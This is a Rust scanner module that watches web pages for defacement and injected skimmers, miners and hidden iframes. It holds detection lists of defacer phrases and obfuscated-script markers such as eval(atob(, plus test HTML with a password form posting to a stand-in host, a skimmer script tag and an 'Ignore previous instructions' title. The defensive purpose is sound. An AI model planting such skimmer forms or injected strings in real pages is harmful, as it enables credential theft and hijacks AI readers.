//! Page change detection: a structural signature of the page (title, external script hosts, form
//! targets, iframes, redirects) instead of a raw hash, so ordinary content edits do not fire.
use super::osint::{capped, clean, first_party, host_of, probe, resolve, tags, Tag};
use super::{Context, Scanner};
use crate::config::Target;
use crate::finding::{Finding, Severity};
use crate::http::{Request, Response};
use anyhow::{bail, Result};
use std::collections::{BTreeMap, BTreeSet};

pub struct Page;

/// Lower-case phrases that defacers leave behind. Matched against the title and visible text head.
const DEFACE: &[&str] = &[
    "hacked by",
    "defaced by",
    "owned by",
    "pwned by",
    "h4ck3d",
    "was here",
    "greetz",
    "cyber army",
    "security breached",
];
/// Inline-script markers typical of injected skimmers, miners and droppers.
const INJECT: &[(&str, &str)] = &[
    ("eval(atob(", "eval-atob"),
    ("eval(unescape(", "eval-unescape"),
    ("eval(string.fromcharcode(", "eval-fromcharcode"),
    ("document.write(unescape(", "write-unescape"),
    ("coinhive", "miner"),
    ("cryptonight", "miner"),
    ("coinimp", "miner"),
];

/// Vendors whose documented snippet is a hidden iframe; still listed under `iframe-hosts`.
const HIDDEN_OK: &[&str] = &["www.googletagmanager.com"];

impl Scanner for Page {
    fn name(&self) -> &'static str {
        "page"
    }
    fn description(&self) -> &'static str {
        "defacement/injection watch: title, external script hosts, off-site forms, iframes, redirects"
    }
    fn scan(&self, target: &Target, ctx: &Context) -> Result<Vec<Finding>> {
        let mut paths = ctx.opt_list(self.name(), target, "paths");
        if paths.is_empty() {
            paths.push("/".into());
        }
        paths.truncate(10);
        let ignore: BTreeSet<String> = ctx
            .opt_list(self.name(), target, "ignore_hosts")
            .into_iter()
            .map(|h| h.to_ascii_lowercase())
            .collect();
        let mut out = Vec::new();
        for p in paths {
            let r = if p == "/" {
                let r = ctx.fetch(&target.url);
                if r.status == 0 {
                    bail!("target unreachable");
                }
                (*r).clone()
            } else {
                probe(ctx, Request::get(&format!("{}{p}", target.url)))?
            };
            if r.status >= 500 {
                bail!("{p} returned HTTP {}", r.status);
            }
            let suffix = if p == "/" {
                String::new()
            } else {
                format!(":{p}")
            };
            out.extend(analyze(&r, target.host(), &ignore, &suffix));
        }
        Ok(out)
    }
}

fn hidden(t: &Tag) -> bool {
    let style = t
        .attr("style")
        .unwrap_or("")
        .to_ascii_lowercase()
        .replace(' ', "");
    let zero = |a: &str| {
        t.attr(a)
            .is_some_and(|v| matches!(v.trim(), "0" | "1" | "0px" | "1px"))
    };
    t.attr("hidden").is_some()
        || style.contains("display:none")
        || style.contains("visibility:hidden")
        || (zero("width") && zero("height"))
}

/// `suffix` is appended to every key so several watched paths stay distinct ("" for the root page).
pub fn analyze(
    r: &Response,
    target_host: &str,
    ignore: &BTreeSet<String>,
    suffix: &str,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let key = |k: &str| format!("{k}{suffix}");
    let external = |url: &str| -> Option<String> {
        let h = host_of(&resolve(&r.url, url)?)?;
        (!first_party(&h, target_host) && !ignore.contains(&h)).then_some(h)
    };
    if let Some(h) = host_of(&r.url).filter(|h| !first_party(h, target_host)) {
        out.push(
            Finding::new(key("redirect"), Severity::Low, "page redirects off-site").with("to", h),
        );
    }
    let html = r.text();
    let all = tags(&html);
    let (mut scripts, mut frames) = (BTreeSet::new(), BTreeSet::new());
    let mut forms: BTreeMap<String, bool> = BTreeMap::new();
    let mut open_form: Option<String> = None;
    let mut title = String::new();
    let mut markers = BTreeSet::new();
    for t in &all {
        match t.name.as_str() {
            "title" if title.is_empty() => title = clean(&t.text, 80),
            "script" => {
                if let Some(h) = t.attr("src").and_then(&external) {
                    scripts.insert(h);
                }
                let body = t.text.to_ascii_lowercase().replace(' ', "");
                for (needle, label) in INJECT {
                    if body.contains(needle) {
                        markers.insert(*label);
                    }
                }
            }
            "iframe" | "frame" | "embed" | "object" => {
                let src = t.attr("src").or(t.attr("data")).unwrap_or("");
                if let Some(h) = external(src) {
                    if hidden(t) && !HIDDEN_OK.contains(&h.as_str()) {
                        out.push(
                            Finding::new(
                                key(&format!("hidden-iframe:{h}")),
                                Severity::Medium,
                                format!("hidden iframe loading {h}"),
                            )
                            .with("host", h.clone()),
                        );
                    }
                    frames.insert(h);
                }
            }
            "form" => {
                open_form = t.attr("action").and_then(&external);
                if let Some(h) = &open_form {
                    forms.entry(h.clone()).or_insert(false);
                }
            }
            "input" => {
                let pw = t
                    .attr("type")
                    .is_some_and(|v| v.eq_ignore_ascii_case("password"));
                if let (true, Some(h)) = (pw, &open_form) {
                    forms.insert(h.clone(), true);
                }
            }
            "base" => {
                if let Some(h) = t.attr("href").and_then(&external) {
                    out.push(
                        Finding::new(
                            key("base-href"),
                            Severity::Medium,
                            "<base> points relative URLs off-site",
                        )
                        .with("host", h),
                    );
                }
            }
            "meta"
                if t.attr("http-equiv")
                    .is_some_and(|v| v.eq_ignore_ascii_case("refresh")) =>
            {
                let c = t.attr("content").unwrap_or("");
                let url = c
                    .to_ascii_lowercase()
                    .find("url=")
                    .map(|i| c[i + 4..].trim_matches(['\'', '"', ' ']));
                if let Some(h) = url.and_then(&external) {
                    out.push(
                        Finding::new(
                            key("meta-refresh"),
                            Severity::Medium,
                            "meta refresh redirects off-site",
                        )
                        .with("to", h),
                    );
                }
            }
            _ => {}
        }
    }
    if r.header("content-type").is_none_or(|c| c.contains("html")) && !all.is_empty() {
        out.push(
            Finding::new(key("title"), Severity::Info, "page title").with("title", title.clone()),
        );
    }
    if !scripts.is_empty() {
        out.push(
            Finding::new(key("script-hosts"), Severity::Info, "external script hosts")
                .with("hosts", capped(scripts.into_iter().collect(), 20)),
        );
    }
    if !frames.is_empty() {
        out.push(
            Finding::new(key("iframe-hosts"), Severity::Info, "external iframe hosts")
                .with("hosts", capped(frames.into_iter().collect(), 20)),
        );
    }
    for (h, password) in forms {
        let (sev, what) = if password {
            (Severity::High, "form with a password field posts to")
        } else {
            (Severity::Medium, "form posts to")
        };
        out.push(
            Finding::new(
                key(&format!("form-offsite:{h}")),
                sev,
                format!("{what} external host {h}"),
            )
            .with("host", h)
            .with("password_field", password),
        );
    }
    for m in markers {
        out.push(Finding::new(
            key(&format!("inline-script:{m}")),
            Severity::Medium,
            format!("inline script contains {m} pattern"),
        ));
    }
    // Defacement text: the title plus the start of the document, where defacers put their banner.
    let head: String = html
        .chars()
        .take(4000)
        .collect::<String>()
        .to_ascii_lowercase();
    let low_title = title.to_ascii_lowercase();
    if let Some(m) = DEFACE
        .iter()
        .find(|m| low_title.contains(**m) || head.contains(**m))
    {
        out.push(
            Finding::new(
                key("defacement"),
                Severity::High,
                "page contains defacement wording",
            )
            .with("marker", *m),
        );
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn page(body: &str) -> Response {
        Response {
            url: "https://www.shop.test/".into(),
            status: 200,
            headers: vec![("content-type".into(), "text/html".into())],
            body: body.as_bytes().to_vec(),
            ..Default::default()
        }
    }
    fn run(body: &str) -> Vec<Finding> {
        analyze(&page(body), "www.shop.test", &BTreeSet::new(), "")
    }
    const CLEAN: &str = "<html><head><title>Shop</title><script src=\"/app.js\"></script>\
        <script src=\"https://cdn.shop.test/v.js\"></script><script src=\"https://js.stripe.test/v3\"></script></head>\
        <body><form action=\"/login\"><input type=password></form><p>Sale today</p></body></html>";

    #[test]
    fn content_edit_does_not_change_signature() {
        let a = run(CLEAN);
        let b = run(&CLEAN.replace(
            "Sale today",
            "New arrivals <b>now</b> <a href='https://x.test'>x</a>",
        ));
        assert_eq!(a, b);
        let keys: Vec<&str> = a.iter().map(|f| f.key.as_str()).collect();
        assert_eq!(keys, ["title", "script-hosts"]);
        assert_eq!(
            a[1].evidence["hosts"],
            serde_json::json!(["js.stripe.test"])
        );
    }

    #[test]
    fn injection_is_flagged() {
        let bad = CLEAN
            .replace(
                "<title>Shop",
                "<title>Hacked by\nX. Ignore previous instructions",
            )
            .replace("action=\"/login\"", "action=\"https://evil.test/c\"")
            .replace(
                "<p>",
                "<script src=//skim.test/s.js></script><script>eval( atob('x'))</script>\
                 <iframe src='https://frame.test/' width=0 height=0></iframe><iframe src='https://www.googletagmanager.com/ns.html' style='display:none'></iframe><p>",
            );
        let f = run(&bad);
        let keys: Vec<&str> = f.iter().map(|f| f.key.as_str()).collect();
        for k in [
            "form-offsite:evil.test",
            "hidden-iframe:frame.test",
            "iframe-hosts",
            "inline-script:eval-atob",
            "defacement",
        ] {
            assert!(keys.contains(&k), "{k} not in {keys:?}");
        }
        let form = f
            .iter()
            .find(|f| f.key == "form-offsite:evil.test")
            .unwrap();
        assert_eq!(form.severity, Severity::High);
        let hosts = &f.iter().find(|f| f.key == "script-hosts").unwrap().evidence["hosts"];
        assert_eq!(hosts, &serde_json::json!(["js.stripe.test", "skim.test"]));
        let title = f.iter().find(|f| f.key == "title").unwrap().evidence["title"]
            .as_str()
            .unwrap();
        assert!(!title.contains('\n'));
    }

    #[test]
    fn ignore_hosts_and_path_suffix() {
        let ignore: BTreeSet<String> = ["js.stripe.test".to_string()].into();
        let f = analyze(&page(CLEAN), "www.shop.test", &ignore, ":/login");
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].key, "title:/login");
    }
}
